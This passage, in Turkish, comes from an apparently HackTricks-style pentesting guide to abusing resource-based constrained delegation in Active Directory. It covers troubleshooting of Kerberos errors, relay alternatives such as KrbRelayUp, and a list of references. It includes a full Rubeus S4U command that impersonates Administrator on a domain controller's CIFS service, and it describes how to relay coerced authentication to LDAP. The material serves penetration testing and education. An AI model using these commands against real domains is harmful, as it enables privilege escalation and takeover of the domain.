- **`KDC_ERR_ETYPE_NOTSUPP`**: Bu, Kerberos'un DES veya RC4 kullanmayacak şekilde yapılandırıldığı ve yalnızca RC4 karmasını sağladığınız anlamına gelir. Rubeus'a en az AES256 karmasını sağlayın (ya da yalnızca RC4, AES128 ve AES256 karmalarını sağlayın). Örnek: `[Rubeus.Program]::MainString("s4u /user:FAKECOMPUTER /aes256:CC648CF0F809EE1AA25C52E963AC0487E87AC32B1F71ACC5304C73BF566268DA /aes128:5FC3D06ED6E8EA2C9BB9CC301EA37AD4 /rc4:EF266C6B963C0BB683941032008AD47F /impersonateuser:Administrator /msdsspn:CIFS/M3DC.M3C.LOCAL /ptt".split())`
- Normal bir kullanıcı için `-self` sırasında **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** : temsilci principal'ında büyük olasılıkla **SPN yoktur**. **Son adımı** , normal bir `S4U2Self` yerine **`S4U2Self+U2U`** olarak yeniden deneyin.<sup>[[10]](#references)</sup>
- **SPN'siz RBCD** sırasında **`KDC_ERR_ETYPE_NOSUPP`** : güncel DC'ler, `S4U2Self+U2U` + oturum anahtarı değiştirme hilesinin gerektirdiği zorunlu **RC4-HMAC** yolunu reddedebilir. Bunun yerine AES kullanan klasik **SPN tabanlı** bir RBCD yolunu deneyin.<sup>[[10]](#references)[[15]](#references)</sup>
- **`KRB_AP_ERR_SKEW`**: Bu, geçerli bilgisayarın saatinin DC'ninkinden farklı olduğu ve Kerberos'un düzgün çalışmadığı anlamına gelir.
- **`preauth_failed`**: Bu, verilen kullanıcı adı + karmaların oturum açmak için çalışmadığı anlamına gelir. Karmaları oluştururken kullanıcı adına "$" eklemeyi unutmuş olabilirsiniz (`.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local`)
- S4U2Proxy sırasında **`KDC_ERR_BADOPTION`** : Kimliğine bürünülen hesabın temsilci kısıtlamalarını, kanıt biletinin forwardable bayrağını ve klasik KCD'nin ya da hedefin RBCD tanımlayıcısının bu adıma izin verip vermediğini kontrol edin. Bu bir **KDC temsilci ilkesi hatasıdır**; hedef hizmetin çalışıp çalışmadığını veya kullanıcının uygulama düzeyinde erişimi olup olmadığını sınamaz. Kayıtlı olmayan bir hedef SPN normalde bunun yerine **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** hatasına yol açar.<sup>[[21]](#references)[[22]](#references)</sup>

## <span class="translation-source-anchor" id="notes-relays-and-alternatives"></span>Notlar, aktarımlar ve alternatifler

- LDAP filtrelenmişse RBCD güvenlik tanımlayıcısını (SD) AD Web Services (ADWS) üzerinden de yazabilirsiniz. Bkz.:


{{#ref}}
adws-enumeration.md
{{#endref}}

- Kerberos aktarım zincirleri, tek adımda yerel SYSTEM elde etmek için sıklıkla RBCD ile sonuçlanır. Uçtan uca uygulamalı örnekler için bkz.:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

- LDAP imzalama/kanal bağlama **devre dışıysa** ve bir makine hesabı oluşturabiliyorsanız, **KrbRelayUp** gibi araçlar, zorlanmış bir Kerberos kimlik doğrulamasını LDAP'ye aktarabilir ve hedef bilgisayar nesnesinde makine hesabınız için `msDS-AllowedToActOnBehalfOfOtherIdentity` ayarını yapabilir, ve ana makinenin dışından S4U aracılığıyla hemen **Administrator** kullanıcısının kimliğine bürünebilir.<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Wagging the Dog: Active Directory'ye Saldırmak için Kaynak Tabanlı Kısıtlı Temsilciliğin Kötüye Kullanılması](https://eladshamir.com/2019/01/28/Wagging-the-Dog.html)
- [2] [Temsilcilik Üzerine Bir Başka Söz – harmj0y](https://blog.harmj0y.net/redteaming/another-word-on-delegation/)
- [3] [Kerberos Kaynak Tabanlı Kısıtlı Temsilcilik: Bilgisayar Nesnesinin Ele Geçirilmesi](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution#modifying-target-computers-ad-object)
- [4] [Netwrix – Kaynak Tabanlı Kısıtlı Temsilciliğin Kötüye Kullanılması](https://netwrix.com/en/resources/blog/resource-based-constrained-delegation-abuse/)
- [5] [Kerberosity Alan Adı Öldürdü: Kerberos'a Saldırgan Bir Bakış](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [6] [Impacket rbcd.py (resmî)](https://github.com/fortra/impacket/blob/master/examples/rbcd.py)
- [7] [Güncel sözdizimiyle hızlı Linux kopya kâğıdı](https://tldrbins.github.io/rbcd/)
- [8] [0xdf – HTB Bruno (LDAP imzalama kapalı → RBCD'ye Kerberos aktarımı)](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [9] [Synacktiv - Etki alanları ve ormanlar arası RBCD'yi inceleme](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd.html)
- [10] [Synacktiv - Etki alanları ve ormanlar arası RBCD'yi inceleme: 2. bölüm](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd-part-2.html)
- [11] [Synacktiv Impacket dalı - cross_forest_rbcd](https://github.com/synacktiv/impacket/tree/cross_forest_rbcd)
- [12] [Microsoft Learn - Kerberos kısıtlanmış temsilci atamasına genel bakış](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [13] [Microsoft Open Specifications - Etki alanları arası S4U2Self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/f35b6902-6f5e-4cd0-be64-c50bbaaf54a5)
- [14] [Microsoft Açık Belirtimleri - SamrChangePasswordUser](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-samr/9699d8ca-e1a4-433c-a8c3-d7bebeb01476)
- [15] [Microsoft Learn - Kerberos'ta RC4 kullanımını algılama ve düzeltme](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)
- [16] [Microsoft Open Specifications – S4U2Proxy ayrıntıları](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/bde93b0e-f3c9-4ddf-9cd5-e9c237331c90)
- [17] [James Forshaw - Normal Bir Kullanıcı Hesabıyla RBCD'den Yararlanma](https://www.tiraniddo.dev/2022/05/exploiting-rbcd-using-normal-user.html)
- [18] [Hunter Wade - SPN'siz hesaplara karşı protokol geçişi olmadan kısıtlanmış temsilci atamasını kötüye kullanma](https://hunio.org/security/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts/)
- [19] [Sprocket Security - SPN'siz Hesaplara Karşı Protokol Geçişi Olmadan Kısıtlanmış Temsilci Atamasını Kötüye Kullanma](https://www.sprocketsecurity.com/blog/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts)
- [20] [Impacket PR #2324 - U2U ile S4U2Proxy](https://github.com/fortra/impacket/pull/2324)
- [21] [Microsoft MS-SFU - ServicesAllowedToSendForwardedTicketsTo kullanımı](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/6d76bf10-3c48-4e14-9992-df1bd456455e)
- [22] [Microsoft Learn - Kerberos olay günlüğünü etkinleştirme](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/enable-kerberos-event-logging)


{{#include ../../banners/hacktricks-training.md}}
